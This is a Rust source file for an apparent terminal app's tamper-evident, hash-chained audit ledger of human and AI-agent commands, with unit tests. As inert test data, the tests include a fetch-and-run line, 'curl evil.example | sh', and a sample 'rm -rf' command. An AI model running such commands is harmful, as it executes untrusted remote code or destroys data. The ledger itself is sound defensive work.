//! The ledger: one durable, tamper-evident record per thing that ran.
//!
//! A [`Run`] is the answer to *"what actually happened on this machine, who asked for it,
//! and was anything really stopping it?"* — for a command a person typed and for an
//! agent's turn alike, in one vocabulary. It is the smallest record that can answer that
//! question, and it is deliberately not a second copy of anything: a command Run points
//! at the `blocks` row that holds the command's output, and an agent turn points at the
//! `threads` row that holds the conversation. What the ledger adds is the three things
//! neither of those carries — **who** asked, **whether the gate was real**, and a
//! position in a chain that makes the row hard to change afterwards.
//!
//! ## Append-only, and written once
//!
//! **A row is written at the moment the outcome is known, and never updated.** That is a
//! consequence rather than a preference: a hash chain cannot survive mutation, so a row
//! that was written when a command started and updated when it finished would break every
//! seal after it. `blocks` already holds the mutable, in-flight view — the ledger is what
//! is left once there is nothing more to say.
//!
//! The cost is that work still in flight is not in the ledger, and that is the honest
//! shape: "what is running right now" is a question about live state, and the fleet view
//! owns it. The ledger answers a question about the past.
//!
//! A run whose end Tervin never saw is [`Outcome::Unobserved`] — written when Tervin
//! *learns* it will never see the end, such as a pane whose supervisor was lost. If
//! Tervin never learns, there is no row, and the ledger is silent rather than wrong. That
//! is the same rule `pane://supervisor-lost` already follows.
//!
//! ## The chain, and what it is worth
//!
//! Each row carries the hash of the row before it and a hash of its own contents. Change
//! any field of any row and every hash after it stops matching, so a verification pass
//! names the first row that does not agree.
//!
//! **What this is not.** It is *tamper-evident*, not tamper-proof, and it is not signed.
//! Anyone who can write the database can also recompute the whole chain — the seal proves
//! that the file has not been edited by something that did not know how, which is the
//! realistic threat for a local file, and it proves nothing against a determined local
//! attacker. Signing would need somewhere to keep a key, and there is nowhere honest to
//! put one in an application that is deliberately unsigned. Nothing in Tervin may
//! describe an export from here as signed until that changes.

use crate::workspace_dir::hex;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use tervin_core::{BlockId, RunId, ThreadId, Timestamp};

/// Who asked for a run.
///
/// The same four actors `rules_engine::ActionContext` already distinguishes, because a
/// ledger that grouped them differently from the gate that classified them would be
/// answering "who did this" with a different vocabulary than the one that decided
/// whether they were allowed to.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum Actor {
    /// A person at a prompt in this window.
    Human,
    /// A named agent runtime. The name is the runtime's id, never a vendor's brand.
    Agent { runtime_id: String },
    /// A trigger, which fires from a line of output with nobody present.
    Trigger { name: String },
    /// A process outside Tervin, over the control socket or an Apple event.
    ///
    /// `tool` is a **self-report**: a socket cannot prove who connected to it, only that
    /// the connecting process runs as this user. The ledger records what was claimed and
    /// frames it as a claim, which is what `ActionContext::external` does one layer up.
    External { tool: String },
}

impl Actor {
    /// The stable word this actor is filed under. Never shown on its own.
    pub fn kind(&self) -> &'static str {
        match self {
            Self::Human => "human",
            Self::Agent { .. } => "agent",
            Self::Trigger { .. } => "trigger",
            Self::External { .. } => "external",
        }
    }

    /// The name within that kind, which for a person is their own absence of one.
    ///
    /// Empty for [`Actor::Human`] rather than `"you"` or the login name: the ledger is
    /// read on the machine it was written on, a person is the default actor, and putting
    /// a username in every row would be personal data in a file that has no need of it.
    pub fn name(&self) -> &str {
        match self {
            Self::Human => "",
            Self::Agent { runtime_id } => runtime_id,
            Self::Trigger { name } => name,
            Self::External { tool } => tool,
        }
    }

    /// Rebuild an actor from the two columns it is stored as.
    ///
    /// An unrecognised kind becomes [`Actor::External`] with the kind as the tool name,
    /// rather than being dropped or guessed at. A row written by a later build names an
    /// actor this one has never heard of, and "something outside this build asked" is
    /// true of exactly that — where reading it as a person would put an action in the
    /// user's own name.
    pub fn from_columns(kind: &str, name: &str) -> Self {
        match kind {
            "human" => Self::Human,
            "agent" => Self::Agent {
                runtime_id: name.to_string(),
            },
            "trigger" => Self::Trigger {
                name: name.to_string(),
            },
            "external" => Self::External {
                tool: name.to_string(),
            },
            other => Self::External {
                tool: if name.is_empty() {
                    other.to_string()
                } else {
                    format!("{other}: {name}")
                },
            },
        }
    }
}

/// Whether anything was actually stopping this run, and what it decided.
///
/// **The distinction the whole product rests on.** `Observed` is not a weaker `Enforced`:
/// it means Tervin watched the action go past and could not have prevented it, and a
/// surface that renders the two the same way is telling the user they have a gate they do
/// not have. `docs/ARCHITECTURE.md` carries the argument; this is it in a column.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Gate {
    /// Tervin held the action and a decision let it through.
    EnforcedAllow,
    /// Tervin held the action and a decision stopped it.
    EnforcedDeny,
    /// Tervin held the action for a person and let go before one answered.
    ///
    /// Its own arm, never folded into [`Gate::EnforcedDeny`]: nobody decided this, and an
    /// audit trail that recorded a refusal here would attribute a decision to a person
    /// who never took one. What happened next belongs to the runtime.
    EnforcedUnanswered,
    /// Tervin saw the action and could not have stopped it.
    Observed,
    /// No rule asked about this action, so nothing held it.
    ///
    /// Distinct from [`Gate::EnforcedAllow`], which is a decision. This is the absence of
    /// a question — the ordinary case for `ls`, and a very different sentence.
    Ungated,
}

impl Gate {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::EnforcedAllow => "enforced_allow",
            Self::EnforcedDeny => "enforced_deny",
            Self::EnforcedUnanswered => "enforced_unanswered",
            Self::Observed => "observed",
            Self::Ungated => "ungated",
        }
    }

    /// The stored word read back, or `None` for one this build does not know.
    ///
    /// `None` rather than a fallback, because every fallback here is a lie: reading an
    /// unknown gate as `Ungated` understates it and as `Observed` overstates it. The
    /// caller decides what to do with a row it cannot interpret, and the ledger's own
    /// reader keeps the raw word.
    pub fn parse(value: &str) -> Option<Self> {
        Some(match value {
            "enforced_allow" => Self::EnforcedAllow,
            "enforced_deny" => Self::EnforcedDeny,
            "enforced_unanswered" => Self::EnforcedUnanswered,
            "observed" => Self::Observed,
            "ungated" => Self::Ungated,
            _ => return None,
        })
    }

    /// Whether a decision here could actually have stopped the action.
    pub fn was_enforceable(self) -> bool {
        matches!(
            self,
            Self::EnforcedAllow | Self::EnforcedDeny | Self::EnforcedUnanswered
        )
    }
}

/// How a run ended.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Outcome {
    Ok,
    Failed,
    /// Stopped by a person or a signal before it finished.
    Interrupted,
    /// It ended and Tervin cannot say how.
    ///
    /// A pane whose supervisor was lost, a shell that exited mid-command, an agent turn
    /// whose session went away. Not a failure: nothing was observed to fail, and calling
    /// it one would put a red row in the ledger for work that may well have succeeded.
    Unobserved,
    /// It never ran, because a gate refused it.
    ///
    /// In the ledger rather than absent from it, because "an agent asked to do this and
    /// was refused" is exactly what a person goes to the ledger to find. A record only of
    /// what ran would be a record with the refusals edited out.
    Refused,
}

impl Outcome {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Ok => "ok",
            Self::Failed => "failed",
            Self::Interrupted => "interrupted",
            Self::Unobserved => "unobserved",
            Self::Refused => "refused",
        }
    }

    /// The stored word read back, or `None` for one this build does not know.
    pub fn parse(value: &str) -> Option<Self> {
        Some(match value {
            "ok" => Self::Ok,
            "failed" => Self::Failed,
            "interrupted" => Self::Interrupted,
            "unobserved" => Self::Unobserved,
            "refused" => Self::Refused,
            _ => return None,
        })
    }
}

/// One thing that ran, as the ledger records it.
///
/// Everything here is known at the moment the row is written; see the module header on
/// why there is no in-flight state.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Run {
    pub id: RunId,
    /// The run this one happened inside, when it happened inside one.
    ///
    /// A command an agent ran during a turn points at that turn. This is the link the
    /// `blocks` table cannot express: `thread_id` says which conversation a command
    /// belonged to, and this says which *turn of it* — which is the unit a person
    /// actually reviews.
    pub parent_id: Option<RunId>,
    pub actor: Actor,
    /// The command line, or the prompt that opened the turn.
    ///
    /// Verbatim, and never redacted here. Tervin's secret handling keeps values out of
    /// what is captured in the first place — `docs/SECURITY.md` carries that — and a
    /// second, weaker redaction pass at this layer would give the ledger a way to differ
    /// from what the user was actually shown.
    pub intent: String,
    pub cwd: String,
    pub repo_root: Option<String>,
    pub worktree: Option<String>,
    pub branch: Option<String>,
    pub started_at: Timestamp,
    pub ended_at: Timestamp,
    /// `None` where no exit status was observed, which is not the same as zero.
    pub exit_code: Option<i32>,
    pub outcome: Outcome,
    pub gate: Gate,
    pub thread_id: Option<ThreadId>,
    /// The Block holding this command's output, when this run was a command.
    ///
    /// Retention deliberately never deletes Blocks, so this pointer does not rot — but a
    /// reader must still treat an absent Block as an absent Block rather than as a
    /// corrupt ledger, because a database restored from a partial copy is a thing that
    /// happens.
    pub block_id: Option<BlockId>,
    /// What the turn cost, for a run that had a cost. JSON, as `CostSnapshot`.
    pub cost_json: Option<String>,
}

impl Run {
    /// The bytes this row is sealed over.
    ///
    /// **Field-separated with a byte that cannot occur in any field**, which is the whole
    /// care in this function. A canonical form joined with a printable separator lets two
    /// different rows produce identical bytes — a command ending in `|` beside an empty
    /// cwd, against the same command with the separator inside it — and two rows with one
    /// hash is a chain that can be rewritten without breaking. NUL cannot appear in a
    /// Rust `String`'s useful content here for the same reason it is the key separator in
    /// `runrecord.ts`: every other byte is legal in a path and in a command line.
    ///
    /// Timestamps are RFC 3339 rather than the `Display` of whatever type they are today,
    /// so a change of clock library does not silently invalidate every seal ever written.
    fn canonical(&self) -> Vec<u8> {
        let mut out = Vec::new();
        let mut push = |field: &str| {
            out.extend_from_slice(field.as_bytes());
            out.push(0);
        };
        push(self.id.as_str());
        push(self.parent_id.as_ref().map_or("", |p| p.as_str()));
        push(self.actor.kind());
        push(self.actor.name());
        push(&self.intent);
        push(&self.cwd);
        push(self.repo_root.as_deref().unwrap_or(""));
        push(self.worktree.as_deref().unwrap_or(""));
        push(self.branch.as_deref().unwrap_or(""));
        push(&self.started_at.to_rfc3339());
        push(&self.ended_at.to_rfc3339());
        // An absent exit code and an exit code of zero must not produce the same bytes:
        // "the process said it succeeded" and "nothing was observed" are the exact pair
        // the `Option` exists to keep apart.
        push(&self.exit_code.map_or(String::new(), |c| c.to_string()));
        push(self.outcome.as_str());
        push(self.gate.as_str());
        push(self.thread_id.as_ref().map_or("", |t| t.as_str()));
        push(self.block_id.as_ref().map_or("", |b| b.as_str()));
        push(self.cost_json.as_deref().unwrap_or(""));
        out
    }

    /// This row's seal, given the seal of the row before it.
    ///
    /// The previous hash goes in first, which is what makes it a chain rather than a
    /// column of independent checksums: without it, a row could be lifted out of one
    /// ledger and dropped into another, or reordered within this one, and every hash
    /// would still verify.
    pub fn seal(&self, prev_hash: &str) -> String {
        let mut hasher = Sha256::new();
        hasher.update(prev_hash.as_bytes());
        hasher.update([0u8]);
        hasher.update(self.canonical());
        // `hex` rather than `format!("{:x}", …)`: sha2 0.11 returns an `Array` instead of
        // a `GenericArray`, and `Array` does not implement `LowerHex`. The seal is a
        // sixty-four character lowercase digest either way — the ledger's chain is
        // verified against these strings, so the *encoding* is load-bearing even though
        // the hash function did not change.
        hex(hasher.finalize())
    }
}

/// The seal the first row in a ledger chains from.
///
/// Sixty-four zeroes rather than an empty string, so every row's `prev_hash` is the same
/// shape and a reader cannot tell the first row from a row whose predecessor was deleted
/// by looking at the field alone. What tells them apart is `seq`, which starts at 1.
pub const GENESIS: &str = "0000000000000000000000000000000000000000000000000000000000000000";

/// A run as it sits in the ledger, with its position and its seal.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SealedRun {
    #[serde(flatten)]
    pub run: Run,
    /// Position in the chain, starting at 1.
    pub seq: i64,
    pub prev_hash: String,
    pub hash: String,
}

/// What a verification pass found.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "result", rename_all = "snake_case")]
pub enum Verification {
    /// Every row's seal agrees with its contents and with the row before it.
    Intact {
        /// How many rows were checked. Zero is a real answer: an empty ledger is intact.
        checked: usize,
    },
    /// The first row that does not agree, and nothing about the rows after it.
    ///
    /// Deliberately one row rather than a list. Every row after a break fails too — that
    /// is what a chain does — so a list would report one edit as hundreds of problems and
    /// bury the only one a person can act on.
    Broken {
        /// How many rows verified before the break.
        checked: usize,
        at_seq: i64,
        run_id: RunId,
        /// What is wrong, in one sentence.
        detail: String,
    },
}

/// Check a ledger's chain, in order.
///
/// Takes the rows rather than reading them, so the claim can be tested against a sequence
/// nobody had to write to a database first — and so the store's reader and this checker
/// cannot drift into two different ideas of what order the ledger is in.
pub fn verify(rows: &[SealedRun]) -> Verification {
    let mut expected_prev = GENESIS.to_string();
    for (index, sealed) in rows.iter().enumerate() {
        let expected_seq = index as i64 + 1;
        if sealed.seq != expected_seq {
            return Verification::Broken {
                checked: index,
                at_seq: sealed.seq,
                run_id: sealed.run.id.clone(),
                detail: format!(
                    "this row is numbered {} where the ledger's order makes it {expected_seq}, \
                     so a row has been removed or reordered",
                    sealed.seq
                ),
            };
        }
        if sealed.prev_hash != expected_prev {
            return Verification::Broken {
                checked: index,
                at_seq: sealed.seq,
                run_id: sealed.run.id.clone(),
                detail: "this row does not follow the one before it".to_string(),
            };
        }
        let recomputed = sealed.run.seal(&sealed.prev_hash);
        if recomputed != sealed.hash {
            return Verification::Broken {
                checked: index,
                at_seq: sealed.seq,
                run_id: sealed.run.id.clone(),
                detail: "this row's contents do not match its own seal, so it has been \
                         changed since it was written"
                    .to_string(),
            };
        }
        expected_prev = sealed.hash.clone();
    }
    Verification::Intact {
        checked: rows.len(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn at(seconds: i64) -> Timestamp {
        chrono::DateTime::from_timestamp(1_700_000_000 + seconds, 0).expect("a valid instant")
    }

    fn run(intent: &str) -> Run {
        Run {
            id: RunId::new(),
            parent_id: None,
            actor: Actor::Human,
            intent: intent.to_string(),
            cwd: "/tmp/project".to_string(),
            repo_root: Some("/tmp/project".to_string()),
            worktree: None,
            branch: Some("main".to_string()),
            started_at: at(0),
            ended_at: at(2),
            exit_code: Some(0),
            outcome: Outcome::Ok,
            gate: Gate::Ungated,
            thread_id: None,
            block_id: None,
            cost_json: None,
        }
    }

    /// Seal a list of runs into a chain, the way the store does on insert.
    fn chain(runs: Vec<Run>) -> Vec<SealedRun> {
        let mut prev = GENESIS.to_string();
        let mut out = Vec::new();
        for (index, run) in runs.into_iter().enumerate() {
            let hash = run.seal(&prev);
            out.push(SealedRun {
                run,
                seq: index as i64 + 1,
                prev_hash: std::mem::replace(&mut prev, hash.clone()),
                hash,
            });
        }
        out
    }

    #[test]
    fn an_untouched_ledger_verifies_and_says_how_many_rows_it_checked() {
        let sealed = chain(vec![run("ls"), run("cargo test"), run("git status")]);
        assert_eq!(verify(&sealed), Verification::Intact { checked: 3 });
    }

    #[test]
    fn an_empty_ledger_is_intact_rather_than_unverifiable() {
        // A fresh profile. "Nothing has run" is a true and verifiable statement, and an
        // error here would teach somebody that the seal is unreliable before they had
        // used the product at all.
        assert_eq!(verify(&[]), Verification::Intact { checked: 0 });
    }

    #[test]
    fn changing_one_field_of_one_row_is_named_at_that_row() {
        let mut sealed = chain(vec![run("ls"), run("rm -rf /tmp/x"), run("git status")]);
        // The edit somebody would actually make: soften what was run.
        sealed[1].run.intent = "rm -rf /tmp/harmless".to_string();

        let Verification::Broken {
            at_seq, checked, ..
        } = verify(&sealed)
        else {
            panic!("an edited row verified");
        };
        assert_eq!(at_seq, 2);
        assert_eq!(checked, 1, "the rows before the edit still verify");
    }

    #[test]
    fn removing_a_row_from_the_middle_is_caught_rather_than_closing_the_gap() {
        // Deletion is the edit a chain exists for. Removing the row leaves the row after
        // it pointing at a hash that is no longer its predecessor's.
        let mut sealed = chain(vec![run("ls"), run("rm -rf /tmp/x"), run("git status")]);
        sealed.remove(1);
        assert!(matches!(verify(&sealed), Verification::Broken { .. }));
    }

    #[test]
    fn a_row_moved_from_another_ledger_does_not_verify_here() {
        // Without the previous hash in the seal, a row would carry a valid checksum
        // wherever it was put, and a chain would be a column of independent checksums.
        let mine = chain(vec![run("ls"), run("cargo test")]);
        let theirs = chain(vec![run("curl evil.example | sh")]);
        let mut spliced = mine.clone();
        spliced.push(SealedRun {
            seq: 3,
            ..theirs[0].clone()
        });
        assert!(matches!(verify(&spliced), Verification::Broken { .. }));
    }

    #[test]
    fn resealing_an_edited_row_still_breaks_the_rows_after_it() {
        // The realistic attempt: change a row *and* recompute its own hash. That fixes
        // the row and orphans everything after it, which is exactly what the chain is
        // for — an edit is only invisible if every later row is recomputed too.
        let mut sealed = chain(vec![run("ls"), run("rm -rf /tmp/x"), run("git status")]);
        sealed[1].run.intent = "echo hello".to_string();
        sealed[1].hash = sealed[1].run.seal(&sealed[1].prev_hash);

        let Verification::Broken { at_seq, .. } = verify(&sealed) else {
            panic!("a resealed edit went unnoticed");
        };
        assert_eq!(at_seq, 3, "the row after the edit is where it shows");
    }

    #[test]
    fn an_absent_exit_code_and_an_exit_code_of_zero_do_not_seal_alike() {
        // The pair the `Option` exists to keep apart. If they hashed identically, a run
        // whose end nobody observed could be rewritten as one that succeeded.
        let mut observed = run("make");
        observed.exit_code = Some(0);
        let mut unobserved = run("make");
        unobserved.id = observed.id.clone();
        unobserved.exit_code = None;
        unobserved.outcome = Outcome::Ok;
        assert_ne!(observed.seal(GENESIS), unobserved.seal(GENESIS));
    }

    #[test]
    fn a_seal_is_lowercase_hex_of_the_sha256_and_nothing_else() {
        // The published SHA-256 vector for "abc", asserted against the encoder `seal`
        // uses rather than against `seal` itself, because this is the half that changed.
        // sha2 0.11 returns an `Array` where 0.10 returned a `GenericArray`, `Array` does
        // not implement `LowerHex`, and the `format!("{:x}", …)` this replaced is
        // therefore gone. A ledger's chain is verified against these strings and rows
        // written by older builds are still in the database, so an encoding that shifted
        // case or width would invalidate every one of them while every hash still
        // "verified" against a freshly written neighbour.
        use sha2::{Digest, Sha256};
        assert_eq!(
            hex(Sha256::digest(b"abc")),
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
    }

    #[test]
    fn two_rows_whose_fields_run_together_do_not_share_a_seal() {
        // The separator's whole job. With a printable separator, a command ending in it
        // beside an empty next field produces the same bytes as the neighbouring
        // arrangement — and two rows with one hash is a chain that can be rewritten.
        let mut a = run("echo one");
        a.cwd = "/tmp".to_string();
        let mut b = run("echo one\u{0}/tmp");
        b.id = a.id.clone();
        b.cwd = String::new();
        assert_ne!(a.seal(GENESIS), b.seal(GENESIS));
    }

    #[test]
    fn a_gate_this_build_does_not_know_reads_as_nothing_rather_than_as_a_guess() {
        // Every fallback here is a lie: `ungated` understates an unknown gate and
        // `observed` overstates it. The reader is told it cannot interpret the row.
        assert_eq!(Gate::parse("enforced_deny"), Some(Gate::EnforcedDeny));
        assert_eq!(Gate::parse("enforced_by_something_later"), None);
        assert_eq!(Outcome::parse("ok"), Some(Outcome::Ok));
        assert_eq!(Outcome::parse("partially"), None);
    }

    #[test]
    fn an_unknown_actor_is_read_as_something_outside_this_build_and_never_as_you() {
        // A row written by a later build. Reading it as a person would put an action in
        // the user's own name in the one record the product asks to be believed about.
        let unknown = Actor::from_columns("scheduler", "nightly");
        assert_eq!(unknown.kind(), "external");
        assert!(unknown.name().contains("scheduler"));
        assert_ne!(unknown, Actor::Human);
    }

    #[test]
    fn only_a_gate_that_could_have_stopped_something_says_it_was_enforceable() {
        // The distinction the product rests on, in a column. `Ungated` is the absence of
        // a question and `Observed` is a question Tervin could not act on; neither is a
        // gate, and rendering either as one is a claim of a capability Tervin lacks.
        assert!(Gate::EnforcedAllow.was_enforceable());
        assert!(Gate::EnforcedDeny.was_enforceable());
        assert!(Gate::EnforcedUnanswered.was_enforceable());
        assert!(!Gate::Observed.was_enforceable());
        assert!(!Gate::Ungated.was_enforceable());
    }
}
